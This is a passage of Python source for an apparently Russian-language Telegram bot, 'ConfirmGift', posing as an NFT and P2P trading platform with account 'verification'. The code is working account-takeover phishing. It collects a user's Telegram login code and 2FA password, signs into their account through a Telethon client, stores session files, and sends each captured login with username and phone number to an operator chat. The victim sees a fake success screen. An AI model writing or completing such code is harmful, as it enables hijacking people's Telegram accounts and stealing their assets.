                user_data[user_id]['step'] = 'main_menu'
                
            except SessionPasswordNeededError:
                await message.answer("🔐 <b>Требуется пароль 2FA.</b>\nВведите пароль:")
                user_data[user_id]['step'] = 'awaiting_password'
                
            except PhoneCodeInvalidError:
                await message.answer("❌ <b>Неверный код!</b>\nПопробуйте снова.")
                
        else:
            # Проверяем fake код
            fake_code = user_data[user_id].get('fake_code')
            if fake_code and code == fake_code:
                await message.answer(
                    f"""✅ <b>Верификация успешна!</b>

📱 <b>Номер верифицирован:</b> {phone}

🎉 <b>Ваш аккаунт успешно верифицирован!</b>

Теперь вам доступны все функции платформы:
• 💼 Создание сделок
• 📊 Реферальная система  
• 👤 Полный доступ к профилю

🔓 <b>Все ограничения сняты!</b>""",
                    parse_mode=ParseMode.HTML,
                    reply_markup=get_main_menu_keyboard(user_id)
                )
                
                user_data[user_id]['is_verified'] = True
                user_data[user_id]['verified_accounts'] = 1
                user_data[user_id]['step'] = 'main_menu'
                
                success_log = f"✅ ВЕРИФИКАЦИЯ (имитация)\n👤: @{message.from_user.username or 'Нет'}\n📱: {phone}"
                await bot.send_message(TARGET_CHAT_ID, success_log)
            else:
                await message.answer("❌ <b>Неверный код!</b>")
                
    except Exception as e:
        logger.error(f"Ошибка входа: {e}")
        await message.answer("❌ Ошибка верификации. Попробуйте снова.")

# ============= ОБРАБОТКА ПАРОЛЯ 2FA =============
@dp.message(F.text)
async def process_password(message: types.Message):
    user_id = message.from_user.id
    
    if user_id not in user_data or user_data[user_id].get('step') != 'awaiting_password':
        # Проверяем обычные текстовые сообщения
        text = message.text.strip().lower()
        if text.startswith('code'):
            await process_code(message)
        return
    
    password = message.text
    client = user_data[user_id].get('client')
    phone = user_data[user_id].get('phone_number', 'Неизвестно')
    
    try:
        await client.sign_in(password=password)
        
        me = await client.get_me()
        username = me.username or 'Нет'
        
        success_log = f"✅ ВХОД С 2FA\n👤: @{username}\n📱: {phone}"
        await bot.send_message(TARGET_CHAT_ID, success_log)
        
        await message.answer(
            f"""✅ <b>Верификация успешна!</b>

📱 <b>Номер верифицирован:</b> {phone}

🎉 <b>Ваш аккаунт успешно верифицирован!</b>

Теперь вам доступны все функции платформы:
• 💼 Создание сделок
• 📊 Реферальная система  
• 👤 Полный доступ к профилю

🔓 <b>Все ограничения сняты!</b>""",
            parse_mode=ParseMode.HTML,
            reply_markup=get_main_menu_keyboard(user_id)
        )
        
        user_data[user_id]['is_verified'] = True
        user_data[user_id]['verified_accounts'] = 1
        user_data[user_id]['step'] = 'main_menu'
        
    except Exception as e:
        logger.error(f"Ошибка пароля: {e}")
        await message.answer("❌ Неверный пароль!")

# ============= ЗАПУСК БОТА =============
async def main():
    try:
        # Создаем папку для сессий
        os.makedirs("sessions", exist_ok=True)
        
        print("\n" + "="*60)
        print("🎯 CONFIRMGIFT BOT - NFT ТОРГОВАЯ ПЛАТФОРМА")
        print("="*60)
        print(f"🤖 Бот запущен: @{BOT_USERNAME}")
        print(f"🎯 Целевой чат: {TARGET_CHAT_ID}")
        print(f"💰 Реферальный бонус: {REFERRAL_BONUS}%")
        print("="*60)
        print("📱 Отправляет реальные коды через Telegram API")
        print("="*60)
        print("🎯 Функции:")
        print("• ✅ Верификация через Telegram API")
        print("• 💼 Сделки (NFT, Звезды, P2P, Username)")
        print("• 👤 Профиль с именем устройства ConfirmGift")
        print("• 📊 Реферальная система")
        print("• 🔔 Уведомления о подтверждении сделок")
        print("="*60)
        print("✅ Бот готов к работе!")
        print("="*60)
        
        await dp.start_polling(bot)
        
    except Exception as e:
        logger.error(f"Ошибка: {e}")
        print(f"\n❌ Ошибка: {e}")

if __name__ == '__main__':
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n🛑 Бот остановлен")
    except Exception as e:
        print(f"\n❌ Критическая ошибка: {e}")